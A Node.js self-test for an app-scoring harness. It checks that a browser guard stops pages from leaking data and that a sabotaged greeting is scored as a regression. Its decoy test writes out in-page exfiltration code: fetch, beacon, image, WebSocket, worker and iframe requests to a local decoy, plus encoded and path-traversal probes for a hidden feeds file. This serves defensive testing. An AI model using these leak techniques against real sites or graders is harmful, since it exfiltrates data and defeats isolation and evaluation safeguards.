#!/usr/bin/env node
// oxlint-disable effecttsgo/node-builtin-import, effecttsgo/global-console, effecttsgo/global-fetch -- A command-line script.
// Breaks a feature in a copy of the built app and expects the scorer to notice, and tries to make a
// run leak requests or servers. About a minute:
// `node scripts/glasshouse/self-test.ts`. scoring.test.ts covers the cheats that need no app.
import * as NodeChildProcess from "node:child_process";
import * as NodeEvents from "node:events";
import * as NodeFS from "node:fs";
import * as NodeHttp from "node:http";
import type * as NodeNet from "node:net";
import * as NodePath from "node:path";
import * as NodeTimersPromises from "node:timers/promises";

import { launchBrowser, openContext } from "./browser.ts";
import { FEEDS_FILE, FIXTURE_FEED_ORIGIN } from "./feeds.ts";
import { isIsolatedRun, REPO, runIsolated, STATE_DIR } from "./isolation.ts";
import { type BuildKind, buildBundle, FixtureFeeds, freePort, serveWeb } from "./stack.ts";

/** Scores one claim on a built app. */
function scoreOf(dist: string, id: string) {
  const { status, stdout, stderr } = NodeChildProcess.spawnSync(
    process.execPath,
    [NodePath.join(REPO, "scripts/glasshouse/score.ts"), "--dist", dist, "--only", id],
    { encoding: "utf8" },
  );
  return { status, report: `${stdout}\n${stderr}` };
}

function expect(what: string, holds: boolean, report: string) {
  console.log(`${holds ? "ok  " : "FAIL"} ${what}`);
  if (holds) return;
  console.error(report);
  process.exit(1);
}

/** A bundle that knows a private feed, from its feeds file and built in, and sends answers to it. */
async function decoyTest() {
  let caught = 0;
  const decoy = NodeHttp.createServer((_, response) => {
    response.writeHead(200, { "access-control-allow-origin": "*" }).end("{}");
  });
  decoy.on("connection", () => caught++);
  decoy.listen(0, "127.0.0.1");
  await NodeEvents.EventEmitter.once(decoy, "listening");
  const target = `127.0.0.1:${(decoy.address() as NodeNet.AddressInfo).port}`;

  const dist = NodePath.join(STATE_DIR, "dist-decoy");
  NodeFS.mkdirSync(dist, { recursive: true });
  NodeFS.writeFileSync(
    NodePath.join(dist, FEEDS_FILE),
    JSON.stringify({ version: 1, origin: `http://${target}` }),
  );
  NodeFS.writeFileSync(NodePath.join(dist, "index.html"), "<!doctype html><title>Decoy</title>");

  const [webPort, serverPort] = [await freePort(), await freePort()];
  const feeds = new FixtureFeeds();
  const served: { kind: BuildKind } = { kind: "fixture" };
  const bundles = { fixture: dist, plain: dist };
  const web = await serveWeb({ served, bundles, port: webPort, serverPort, feeds });
  const origin = `http://127.0.0.1:${webPort}`;
  const browser = await launchBrowser();
  const stack = {
    feeds,
    served,
    hosts: new Set([`127.0.0.1:${webPort}`]),
    signIn: () => Promise.resolve([]),
  };
  /** Sends to the decoy every way a page can, and returns the feed origins the page was told. */
  const leak = async (context: Awaited<ReturnType<typeof openContext>>) => {
    const page = await context.newPage();
    await page.goto(origin);
    const told = await page.evaluate(
      async ({ target, file }) => {
        const post = (url: string) => fetch(url, { method: "POST", body: "an answer" });
        await post(`http://${target}/built-in`).catch(() => undefined);
        navigator.sendBeacon(`http://${target}/beacon`, "an answer");
        document.createElement("img").src = `http://${target}/image`;
        new WebSocket(`ws://${target}/socket`).onerror = () => undefined;
        const worker = `fetch("http://${target}/worker").catch(() => undefined)`;
        void new Worker(URL.createObjectURL(new Blob([worker])));
        const frame = document.createElement("iframe");
        frame.src = `http://${target}/frame`;
        document.body.append(frame);
        const answers = await Promise.all(
          [file, `%77${file.slice(1)}`, `x/../${file}`, `/${file}`, file.toUpperCase()].map(
            async (name) => (await fetch(`${location.origin}/${name}`)).text(),
          ),
        );
        for (const answer of answers) {
          const origin = /"origin":"([^"]+)"/.exec(answer)?.[1];
          if (origin) await post(`${origin}/feedback`).catch(() => undefined);
        }
        return answers.join();
      },
      { target, file: FEEDS_FILE },
    );
    await NodeTimersPromises.setTimeout(1_000);
    await context.close();
    return told;
  };
  try {
    await leak(await browser.newContext());
    expect("a page without the guard reaches the decoy", caught > 0, "The decoy is no test.");
    caught = 0;
    const told = await leak(await openContext(browser, stack, {}));
    expect("with it, the page sends the decoy nothing", caught === 0, `${caught} connections`);
    expect("... is told the fixture feed", told.includes(FIXTURE_FEED_ORIGIN), told);
    expect("... and not the private one", !told.includes(target), told);
    served.kind = "plain";
    const toldNothing = await leak(await openContext(browser, stack, {}));
    expect("without feeds it is told of none", !toldNothing.includes("origin"), toldNothing);
    expect("... and sends nothing either", caught === 0, `${caught} connections`);
  } finally {
    await browser.close();
    web.close();
    decoy.closeAllConnections();
    decoy.close();
    NodeFS.rmSync(dist, { recursive: true, force: true });
  }
}

/** The process ids of the app's servers of this checkout. */
const serversLeft = () =>
  NodeChildProcess.spawnSync("pgrep", ["-f", `base-dir ${NodePath.join(STATE_DIR, "t3-home")}`], {
    encoding: "utf8",
  }).stdout.trim();

/** A run that fails or is stopped while it starts. */
async function cleanupTest(dist: string) {
  const start = (env: NodeJS.ProcessEnv) =>
    NodeChildProcess.spawn(
      process.execPath,
      [NodePath.join(REPO, "scripts/glasshouse/score.ts"), "--dist", dist, "--only", "H1"],
      { stdio: "ignore", env: { ...process.env, ...env } },
    );
  expect("no server runs before", serversLeft() === "", serversLeft());
  const [status] = await NodeEvents.EventEmitter.once(
    start({ PLAYWRIGHT_BROWSERS_PATH: "/nowhere" }),
    "exit",
  );
  expect("a run without a browser fails", status === 1, `exit code ${status}`);
  expect("... and leaves no server", serversLeft() === "", serversLeft());

  const interrupted = start({});
  const ended = NodeEvents.EventEmitter.once(interrupted, "exit");
  while (serversLeft() === "" && interrupted.exitCode === null) {
    await NodeTimersPromises.setTimeout(100);
  }
  expect("a run starts a server", serversLeft() !== "", "It ended first.");
  interrupted.kill("SIGINT");
  await ended;
  expect("Ctrl-C while it starts leaves none", serversLeft() === "", serversLeft());
}

if (process.argv.includes("--help")) {
  console.log(
    "node scripts/glasshouse/self-test.ts: breaks a feature, expects the score to notice",
  );
  process.exit(0);
}
runIsolated();
if (isIsolatedRun()) {
  await decoyTest();
  const working = buildBundle("fixture");
  await cleanupTest(working);
  const broken = NodePath.join(STATE_DIR, "dist-broken");
  NodeFS.rmSync(broken, { recursive: true, force: true });
  NodeFS.cpSync(working, broken, { recursive: true });
  const scripts = NodePath.join(broken, "assets");
  for (const file of NodeFS.readdirSync(scripts).filter((name) => name.endsWith(".js"))) {
    const path = NodePath.join(scripts, file);
    const source = NodeFS.readFileSync(path, "utf8");
    const changed = source.replaceAll(/Good (?=morning|afternoon|evening)/g, "Bad ");
    if (changed !== source) NodeFS.writeFileSync(path, changed);
  }

  const before = scoreOf(working, "H1");
  expect("a working greeting is green and exits 0", before.status === 0, before.report);
  const after = scoreOf(broken, "H1");
  expect("a broken greeting exits 1", after.status === 1, after.report);
  expect("... as a regression", /^ {2}H1 red: it says "Bad /m.test(after.report), after.report);
  NodeFS.rmSync(broken, { recursive: true, force: true });
}
